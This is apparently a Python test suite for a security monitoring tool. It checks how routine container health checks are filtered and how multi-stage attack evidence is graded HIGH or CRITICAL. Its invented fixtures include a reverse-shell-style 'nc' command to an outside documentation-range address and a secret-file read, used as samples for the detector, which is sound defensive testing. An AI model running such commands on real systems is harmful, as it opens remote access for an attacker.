#!/usr/bin/env python3
"""
===============================================================================
File: test_goosechain_routine_linking.py
Project: HonkSec / GooseChain - tests for routine-activity filtering and
         linked-evidence CRITICAL verdicts
Purpose:
  Verifies offline, with temporary databases and invented data only, that:
    - rows that are only a container's own configured health check set no
      tactic, so routine-only activity raises no GooseChain verdict;
    - a health check of a container that was recreated or removed since the
      row was recorded stays routine only under the narrow conditions
      (in_container flag, container-runtime parent, exact match to a current
      container's health check, no sensitive-path-read or docker-socket flag);
    - the same command with a sensitive-path-read or docker-socket flag still
      counts as attack evidence;
    - backup-health findings do not map to exfiltration, while other
      backup-monitor findings still do;
    - CRITICAL needs linked evidence: unlinked multi-stage activity becomes
      HIGH (still alerting), linked multi-stage activity stays CRITICAL, and
      missing process data keeps CRITICAL;
    - a missing container snapshot never hides an attack;
    - the alert text names the events behind each tactic, the routine rows
      left out, and why a verdict was lowered;
    - a lowered verdict is recorded quietly only when nothing new arrived.
  The severity comes from the real goosechain-audit binary
  (GOOSECHAIN_LOCAL_RATTLE_BIN).

  Address plan: entities use the RFC 5737 documentation range 192.0.2.0/24.
  Container names, ids and commands are invented.

Usage:
  GOOSECHAIN_LOCAL_RATTLE_BIN=/path/to/goosechain-audit \
      python3 goosechain/tests/test_goosechain_routine_linking.py
===============================================================================
"""
from __future__ import annotations

import importlib.util
import json
import os
import sqlite3
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent.parent
SENSOR = HERE.parent / "sensor" if (HERE.parent / "sensor" / "goosechain.py").is_file() else HERE

TMP = Path(tempfile.mkdtemp(prefix="gc-routine-"))
PROC_DB = TMP / "process.db"
SNAPSHOT = TMP / "containers.json"

# Point the sensor at the temporary fixtures before importing it.
os.environ["GOOSECHAIN_COBRACHICKEN_DB"] = str(PROC_DB)
os.environ["GOOSECHAIN_CONTAINER_SNAPSHOT"] = str(SNAPSHOT)
os.environ.setdefault("GOOSECHAIN_STATE_DIR", str(TMP / "state"))

spec = importlib.util.spec_from_file_location("goosechain", SENSOR / "goosechain.py")
gc = importlib.util.module_from_spec(spec)
sys.modules["goosechain"] = gc
spec.loader.exec_module(gc)

RESULTS: list[tuple[str, bool]] = []


def check(name: str, ok: bool, detail: str = "") -> None:
    """Record and print one assertion result."""
    RESULTS.append((name, bool(ok)))
    print(f"{'PASS' if ok else 'FAIL'} {name}" + (f"  [{detail}]" if detail and not ok else ""), flush=True)


# -----------------------------------------------------------------------------
# Invented fixtures
# -----------------------------------------------------------------------------
T0 = 1_780_000_000_000  # fixed invented start time (ms)
MIN = 60_000
HOUR = 3_600_000
HOST = "192.0.2.134"

CID_WEB = "aaaaaaaaaaa1"   # current container "example-web"
CID_DB = "bbbbbbbbbbb2"    # current container "example-db"
CID_OLD = "ccccccccccc3"   # id of "example-web" before it was recreated
HC_WEB = "curl -fsS http://127.0.0.1:8080/healthz || exit 1"
HC_DB = "example-db-check --quiet"

SNAPSHOT_DATA = [
    {"Id": CID_WEB + "0" * 52, "Name": "/example-web",
     "Config": {"Healthcheck": {"Test": ["CMD-SHELL", HC_WEB]}}},
    {"id": CID_DB, "name": "example-db", "healthcheck": ["CMD", "example-db-check", "--quiet"]},
]


def write_snapshot(data=SNAPSHOT_DATA) -> None:
    """Write (or remove) the container snapshot and clear the sensor caches."""
    if data is None:
        if SNAPSHOT.exists():
            SNAPSHOT.unlink()
    else:
        SNAPSHOT.write_text(json.dumps(data), encoding="utf-8")
    gc._routine_cache.clear()


def write_proc_db(rows: list[dict] | None) -> None:
    """Create the process-monitor database with invented rows (None = no database)."""
    if PROC_DB.exists():
        PROC_DB.unlink()
    gc._routine_cache.clear()
    if rows is None:
        return
    conn = sqlite3.connect(PROC_DB)
    conn.execute(
        "CREATE TABLE cobrachicken_events (event_id TEXT PRIMARY KEY, ts_ms INTEGER, container_id TEXT, "
        "pid INTEGER, ppid INTEGER, binary TEXT, arguments TEXT, parent_binary TEXT)"
    )
    for r in rows:
        conn.execute(
            "INSERT INTO cobrachicken_events VALUES (?,?,?,?,?,?,?,?)",
            (r["id"], r["ts"], r.get("cid", ""), r.get("pid", 0), r.get("ppid", 0),
             r.get("binary", ""), r.get("args", ""), r.get("parent", "")),
        )
    conn.commit()
    conn.close()


def cc_event(eid: str, ts: int, flags: str, risk: int = 3, code: str = "cobrachicken_process_alert",
             src: str = HOST) -> dict:
    """One stored process-monitor row as GooseWatch keeps it."""
    return {
        "event_id": f"cc:{eid}", "ts_ms": ts, "source_tool": "cobrachicken", "kind": "edr_process",
        "event_code": code, "severity": "HIGH" if risk >= 3 else "MEDIUM", "title": "process alert",
        "message": "", "src_ip": src, "dst_ip": "", "risk_code": risk, "flags_csv": flags,
        "raw_json": "{}",
    }


def tool_event(eid: str, ts: int, tool: str, code: str, flags: str, risk: int = 3, raw: dict | None = None,
               src: str = HOST) -> dict:
    """One stored row from another sensor."""
    return {
        "event_id": eid, "ts_ms": ts, "source_tool": tool, "kind": "", "event_code": code,
        "severity": "HIGH" if risk >= 3 else "MEDIUM", "title": code, "message": "", "src_ip": src,
        "dst_ip": "", "risk_code": risk, "flags_csv": flags, "raw_json": json.dumps(raw or {}),
    }


def verdict_for(events: list[dict], entity: str = HOST) -> tuple[dict | None, dict | None]:
    """Aggregate invented events and run the verified core plus the linkage policy."""
    ents = gc.aggregate_entities(events, set(), {})
    if entity not in ents:
        return None, None
    verdicts = gc.run_rattle_correlator(ents, verdict_store=None)
    verdicts = gc.apply_linkage_policy(verdicts, ents)
    for v in verdicts:
        if v["entity"] == entity:
            return v, ents[entity]
    return None, ents[entity]


def health_row(eid: str, ts: int, cid: str, cmd: str = HC_WEB, parent: str = "containerd-shim",
               pid: int = 100, ppid: int = 10) -> dict:
    """Process-monitor record of a health-check run."""
    return {"id": eid, "ts": ts, "cid": cid, "pid": pid, "ppid": ppid,
            "binary": "/bin/sh", "args": "-c " + cmd, "parent": parent}


# -----------------------------------------------------------------------------
# Scenarios
# -----------------------------------------------------------------------------
def test_routine_only_no_alert() -> None:
    """Only health checks: no tactic, no verdict."""
    write_snapshot()
    rows = [health_row(f"h{i}", T0 + i * 5 * MIN, CID_WEB) for i in range(4)]
    write_proc_db(rows)
    events = [cc_event(f"h{i}", T0 + i * 5 * MIN, "in_container,shell_spawned,unexpected_outbound_port",
                       code="cobrachicken_reverse_shell") for i in range(4)]
    ents = gc.aggregate_entities(events, set(), {})
    check("routine-only: health checks produce no GooseChain entity (no alert)", HOST not in ents, str(list(ents)))


def test_healthcheck_same_container() -> None:
    """Health check of a current container is routine; a different command is not."""
    write_snapshot()
    write_proc_db([
        health_row("a", T0, CID_WEB),
        health_row("b", T0 + MIN, CID_DB),  # web command run in the db container
    ])
    idx = gc.load_cobra_process_index()
    check("health check: own container, runtime parent -> routine",
          gc.classify_routine_cobra(cc_event("a", T0, "in_container"), idx) == "healthcheck")
    check("health check: same command in a different current container -> not routine",
          gc.classify_routine_cobra(cc_event("b", T0 + MIN, "in_container"), idx) == "")
    write_proc_db([health_row("c", T0, CID_WEB, parent="bash")])
    idx = gc.load_cobra_process_index()
    check("health check: parent is not the container runtime -> not routine",
          gc.classify_routine_cobra(cc_event("c", T0, "in_container"), idx) == "")


def test_recreated_container() -> None:
    """Health check of a recreated/removed container stays routine only narrowly."""
    write_snapshot()
    write_proc_db([
        health_row("r1", T0, CID_OLD),
        health_row("r2", T0, CID_OLD, parent="bash"),
        health_row("r3", T0, CID_OLD, cmd="curl -fsS http://127.0.0.1:8080/other || exit 1"),
    ])
    idx = gc.load_cobra_process_index()
    check("recreated container: health check stays routine (in_container, runtime parent, exact match)",
          gc.classify_routine_cobra(cc_event("r1", T0, "in_container,unexpected_outbound_port"), idx) == "healthcheck")
    check("recreated container: no in_container flag -> counts",
          gc.classify_routine_cobra(cc_event("r1", T0, "unexpected_outbound_port"), idx) == "")
    check("recreated container: parent not the runtime -> counts",
          gc.classify_routine_cobra(cc_event("r2", T0, "in_container"), idx) == "")
    check("recreated container: command differs from every current health check -> counts",
          gc.classify_routine_cobra(cc_event("r3", T0, "in_container"), idx) == "")
    check("recreated container: sensitive-path-read flag -> counts",
          gc.classify_routine_cobra(cc_event("r1", T0, "in_container,sensitive_path_read"), idx) == "")
    check("recreated container: docker-socket flag -> counts",
          gc.classify_routine_cobra(cc_event("r1", T0, "in_container,docker_sock_access"), idx) == "")


def test_sensitive_flags_still_count() -> None:
    """The health-check command with a sensitive flag still counts."""
    write_snapshot()
    write_proc_db([health_row("s1", T0, CID_WEB)])
    idx = gc.load_cobra_process_index()
    check("same command with sensitive-path-read flag still counts",
          gc.classify_routine_cobra(cc_event("s1", T0, "in_container,sensitive_path_read"), idx) == "")
    check("same command with docker-socket flag still counts",
          gc.classify_routine_cobra(cc_event("s1", T0, "in_container,docker_sock_access"), idx) == "")


def attack_events(linked: bool) -> tuple[list[dict], list[dict]]:
    """
    Multi-stage activity from two tools: a canary touch (credential access) and
    a process row labelled reverse shell (execution + C2). Linked: 2 minutes
    apart. Unlinked: 3 hours apart, different containers and processes.
    """
    t_proc = T0 + (2 * MIN if linked else 3 * HOUR)
    rows = [{"id": "p1", "ts": t_proc, "cid": CID_DB if not linked else CID_WEB, "pid": 500, "ppid": 400,
             "binary": "/bin/sh", "args": "-c nc 198.51.100.106 4444", "parent": "example-daemon"}]
    events = [
        tool_event("g1", T0, "goosetrap", "canary_touch", "canary", risk=3),
        cc_event("p1", t_proc, "in_container,shell_spawned,unexpected_outbound_port",
                 code="cobrachicken_reverse_shell"),
    ]
    return events, rows


def test_unlinked_high() -> None:
    """Unlinked multi-stage activity: HIGH, not CRITICAL."""
    write_snapshot()
    events, rows = attack_events(linked=False)
    write_proc_db(rows)
    v, rec = verdict_for(events)
    check("unlinked multi-stage: verdict is HIGH, not CRITICAL",
          v is not None and v["severity"] == "HIGH", str(v))
    check("unlinked multi-stage: marked as lowered from CRITICAL",
          v is not None and v.get("linkage") == "unlinked_downgraded_to_high", str(v and v.get("linkage")))
    text = gc.build_tactic_sources_text(rec or {})
    check("alert text: says why the verdict was lowered", "Lowered from CRITICAL" in text, text)
    check("alert text: names the events behind the tactics", "Tactic sources:" in text and "CredAccess" in text, text)


def test_linked_critical() -> None:
    """Linked multi-stage activity stays CRITICAL."""
    write_snapshot()
    events, rows = attack_events(linked=True)
    write_proc_db(rows)
    v, _rec = verdict_for(events)
    check("linked multi-stage (close in time): stays CRITICAL",
          v is not None and v["severity"] == "CRITICAL", str(v))
    # Far apart in time but in the same container, plus a second tool: linked by container.
    rows = [
        {"id": "p1", "ts": T0, "cid": CID_WEB, "pid": 500, "ppid": 400, "binary": "/bin/cat",
         "args": "/srv/example/secret", "parent": "example-daemon"},
        {"id": "p2", "ts": T0 + 3 * HOUR, "cid": CID_WEB, "pid": 700, "ppid": 400,
         "binary": "/bin/sh", "args": "-c nc 198.51.100.106 4444", "parent": "example-daemon"},
    ]
    events = [
        cc_event("p1", T0, "in_container,sensitive_path_read"),
        cc_event("p2", T0 + 3 * HOUR, "in_container,shell_spawned,unexpected_outbound_port",
                 code="cobrachicken_reverse_shell"),
        tool_event("g2", T0 + 3 * HOUR + MIN, "gooseeye", "gooseeye_port_scan", "port_sweep", risk=3),
    ]
    write_proc_db(rows)
    v, _rec = verdict_for(events)
    check("linked multi-stage (same container, hours apart): stays CRITICAL",
          v is not None and v["severity"] == "CRITICAL" and v.get("linkage") == "linked", str(v))


def test_missing_process_data_keeps_critical() -> None:
    """Missing process data: linkage unknown, CRITICAL kept."""
    write_snapshot()
    events, _rows = attack_events(linked=False)
    write_proc_db(None)
    v, rec = verdict_for(events)
    check("missing process data: unlinked-looking CRITICAL is kept",
          v is not None and v["severity"] == "CRITICAL", str(v))
    check("missing process data: alert says linkage data missing",
          "Linkage data missing" in gc.build_tactic_sources_text(rec or {}), gc.build_tactic_sources_text(rec or {}))


def test_missing_snapshot_does_not_hide_attack() -> None:
    """Missing container snapshot: health-check rule off, attack still CRITICAL."""
    write_snapshot(None)
    events, rows = attack_events(linked=True)
    rows.append(health_row("h1", T0 + MIN, CID_WEB))
    events.append(cc_event("h1", T0 + MIN, "in_container,unexpected_outbound_port"))
    write_proc_db(rows)
    v, rec = verdict_for(events)
    check("missing snapshot: linked attack still CRITICAL",
          v is not None and v["severity"] == "CRITICAL", str(v))
    check("missing snapshot: no row treated as a health check",
          not (rec or {}).get("routine_events"), str((rec or {}).get("routine_events")))
    write_snapshot()


def test_healthchecks_left_out_of_attack() -> None:
    """Health checks mixed with an attack are left out and named in the alert."""
    write_snapshot()
    events, rows = attack_events(linked=True)
    for i in range(3):
        rows.append(health_row(f"h{i}", T0 + (i + 3) * MIN, CID_WEB))
        events.append(cc_event(f"h{i}", T0 + (i + 3) * MIN, "in_container,unexpected_outbound_port"))
    write_proc_db(rows)
    v, rec = verdict_for(events)
    check("attack with health checks: health checks left out", len((rec or {}).get("routine_events") or []) == 3,
          str((rec or {}).get("routine_events")))
    text = gc.build_tactic_sources_text(rec or {})
    check("alert text: says how many health checks were left out", "3 container health check(s) left out" in text, text)


def test_backup_health() -> None:
    """Backup-health findings are not exfiltration; other findings still are."""
    write_snapshot()
    write_proc_db([])
    ev = tool_event("b1", T0, "henhouse", "backup_integrity", "SNAPSHOT_COUNT_DROPPED", risk=2,
                    raw={"verdict": {"reason_codes": ["SNAPSHOT_COUNT_DROPPED"]}})
    ents = gc.aggregate_entities([ev], set(), {})
    rec = ents.get(HOST) or {}
    # With no tactic left, the entity gets no verdict at all.
    check("backup health: snapshot count dropped is not exfiltration",
          not rec.get("exfiltration"), str(ents))
    mixed = [ev, tool_event("g3", T0 + MIN, "gooseeye", "gooseeye_port_scan", "port_sweep", risk=3)]
    rec_m = gc.aggregate_entities(mixed, set(), {}).get(HOST) or {}
    check("backup health: still a backup-degraded modifier next to another tactic",
          rec_m.get("backup_degraded") and not rec_m.get("exfiltration"), str(rec_m.get("backup_degraded")))
    ev2 = tool_event("b2", T0, "henhouse", "ransomware_integrity", "RANSOMWARE_EXTENSION_BURST", risk=3,
                     raw={"verdict": {"reason_codes": ["RANSOMWARE_EXTENSION_BURST"]}})
    ents2 = gc.aggregate_entities([ev2], set(), {})
    check("backup monitor: ransomware finding still maps to exfiltration",
          bool(ents2.get(HOST)) and ents2[HOST].get("exfiltration"))


def test_downgrade_quiet() -> None:
    """A lowered verdict is quiet only when no tactic and no tactic row is new."""
    rec = {"evidence": [{"event_id": "x1", "phases": ["recon"], "routine": ""}]}
    prev = {"phase_mask": 3, "tactic_event_ids": ["x1"]}
    check("downgrade: nothing new -> quiet", gc.downgrade_can_stay_quiet(prev, {"phase_mask": 1}, rec))
    check("downgrade: new tactic -> alert", not gc.downgrade_can_stay_quiet(prev, {"phase_mask": 7}, rec))
    rec2 = {"evidence": [{"event_id": "x1", "phases": ["recon"]}, {"event_id": "x2", "phases": ["recon"]}]}
    check("downgrade: new tactic-setting row -> alert", not gc.downgrade_can_stay_quiet(prev, {"phase_mask": 1}, rec2))
    check("downgrade: stored ids missing -> alert",
          not gc.downgrade_can_stay_quiet({"phase_mask": 3}, {"phase_mask": 1}, rec))


def test_git_service_names_config() -> None:
    """Known git handshakes are noise only for configured service names; default is none."""
    ev = {"source_tool": "goosetrap", "event_code": "credential_stuffing", "src_ip": "192.0.2.33",
          "title": "git 401 from example-git", "message": "", "ts_ms": T0}
    saved = gc.GIT_SERVICE_NAMES
    try:
        gc.GIT_SERVICE_NAMES = ()
        check("git handshake: no configured service names -> event still counts",
              gc.classify_noise_event(ev) == "", gc.classify_noise_event(ev))
        gc.GIT_SERVICE_NAMES = ("example-git",)
        check("git handshake: configured service name from infrastructure host -> routine",
              gc.classify_noise_event(ev) == "known-git-backup-handshake", gc.classify_noise_event(ev))
        other = dict(ev, src_ip="203.0.113.108")
        check("git handshake: configured name but not an infrastructure host -> counts",
              gc.classify_noise_event(other) == "", gc.classify_noise_event(other))
    finally:
        gc.GIT_SERVICE_NAMES = saved


def main() -> int:
    """Run all scenarios and print the summary line."""
    binary = os.environ.get("GOOSECHAIN_LOCAL_RATTLE_BIN", "")
    if not binary or not os.path.exists(binary):
        check("goosechain-audit binary available", False, binary)
    for fn in (test_routine_only_no_alert, test_healthcheck_same_container, test_recreated_container,
               test_sensitive_flags_still_count, test_unlinked_high, test_linked_critical,
               test_missing_process_data_keeps_critical, test_missing_snapshot_does_not_hide_attack,
               test_healthchecks_left_out_of_attack, test_backup_health, test_downgrade_quiet,
               test_git_service_names_config):
        try:
            fn()
        except Exception as exc:  # a crash is a failure, never a silent skip
            import traceback
            traceback.print_exc()
            check(fn.__name__ + " crashed", False, repr(exc))
    bad = [n for n, ok in RESULTS if not ok]
    print(f"SUMMARY {len(RESULTS) - len(bad)}/{len(RESULTS)} passed; failed={bad}")
    return 1 if bad or not RESULTS else 0


if __name__ == "__main__":
    sys.exit(main())
